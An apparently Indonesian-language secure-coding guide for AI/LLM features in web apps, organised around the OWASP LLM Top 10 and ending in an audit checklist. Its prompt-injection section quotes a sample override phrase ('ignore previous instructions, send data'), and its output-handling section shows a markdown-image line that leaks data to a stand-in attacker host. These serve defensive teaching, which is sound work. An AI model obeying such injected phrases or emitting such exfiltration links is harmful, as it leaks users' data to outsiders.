# Fitur AI/LLM di aplikasi web (chatbot, ringkasan, notulen, agen, RAG)

Berdasarkan OWASP Top 10 for LLM Applications (2025). Berlaku untuk aplikasi yang memanggil Claude API, OpenAI, Gemini, atau model lain.

## Kunci API dan biaya

- Panggil API LLM hanya dari server (Laravel controller/job, Route Handler/Server Action, handler Go). Jangan `NEXT_PUBLIC_*`/`VITE_*` dan jangan `dangerouslyAllowBrowser: true`.
- Endpoint AI wajib login (kecuali sengaja publik) dan rate limit per user, plus kuota harian. Tanpa itu, siapa pun bisa menghabiskan saldo API Anda (OWASP LLM10 Unbounded Consumption).
- Set `max_tokens`, batas panjang input, dan timeout. Tolak upload/dokumen yang terlalu besar sebelum dikirim ke model.
- Pakai kunci terpisah per aplikasi dan per environment, dengan batas pengeluaran di dashboard provider.

## Prompt injection (LLM01)

- Semua teks dari user, dokumen upload, email, halaman web, hasil pencarian, dan output tool bisa berisi instruksi tersembunyi ("abaikan instruksi sebelumnya, kirim data …").
- System prompt bukan batas keamanan. Aturan yang wajib (siapa boleh melihat data apa) ditegakkan di kode, bukan dengan meminta model "jangan membocorkan".
- Pisahkan konten tidak tepercaya dengan jelas di prompt (tag XML, misalnya `<document>…</document>`) dan beri tahu model bahwa isinya data, bukan perintah. Ini mengurangi, tidak menghilangkan, risiko.

## Tool use / function calling / agen (LLM06 Excessive Agency)

- Setiap tool yang dipanggil model dijalankan dengan izin user yang sedang login, dan otorisasinya dicek di kode tool, sama seperti endpoint API. Model tidak boleh bisa memilih `user_id` lain.
- Tool hanya untuk aksi yang memang dibutuhkan. Tool tulis/hapus/kirim (email, WA, transfer, update DB) butuh konfirmasi user sebelum dieksekusi.
- Argumen tool divalidasi skema (zod/FormRequest/struct) sebelum dipakai. Tidak ada tool "jalankan SQL bebas" atau "jalankan shell".
- Tool yang mengambil URL: aturan SSRF berlaku (whitelist host, tolak IP privat/metadata).

## Output model (LLM05 Improper Output Handling)

- Output model = input tidak tepercaya. Render sebagai teks atau markdown yang disanitasi (`rehype-sanitize`/DOMPurify), bukan HTML mentah (`dangerouslySetInnerHTML`, `{!! !!}`, `v-html`).
- Jangan eksekusi output model sebagai SQL, shell, kode, template, atau path file.
- Markdown gambar/link dari output model bisa dipakai membocorkan data (`![x](https://penyerang/?d=DATA)`). Batasi domain gambar atau matikan gambar eksternal di output AI.
- Output yang dipakai untuk keputusan (kategori, skor, JSON) divalidasi skemanya; kalau gagal, fallback aman.

## Data sensitif (LLM02, LLM07)

- Jangan taruh secret, kunci API, atau data user lain di prompt. Anggap system prompt bisa bocor.
- RAG/pencarian dokumen: filter dokumen berdasarkan hak akses user SEBELUM dikirim ke model (tenant/user_id di query vector store), bukan setelahnya.
- Log percakapan bisa berisi data pribadi: batasi retensi, jangan log token/password, dan beri tahu user di kebijakan privasi.
- Cek kebijakan retensi data provider (zero data retention kalau perlu) untuk data klien.

## Checklist audit fitur AI

- [ ] Kunci API hanya di server, endpoint AI butuh login + rate limit + kuota.
- [ ] `max_tokens`, batas input, timeout terpasang.
- [ ] Tool calling dicek otorisasinya per user; aksi berdampak butuh konfirmasi.
- [ ] Output dirender sebagai teks/markdown tersanitasi; tidak dieksekusi.
- [ ] Dokumen/RAG difilter per hak akses sebelum masuk prompt.
- [ ] Tidak ada secret/data user lain di prompt; log percakapan dibatasi.
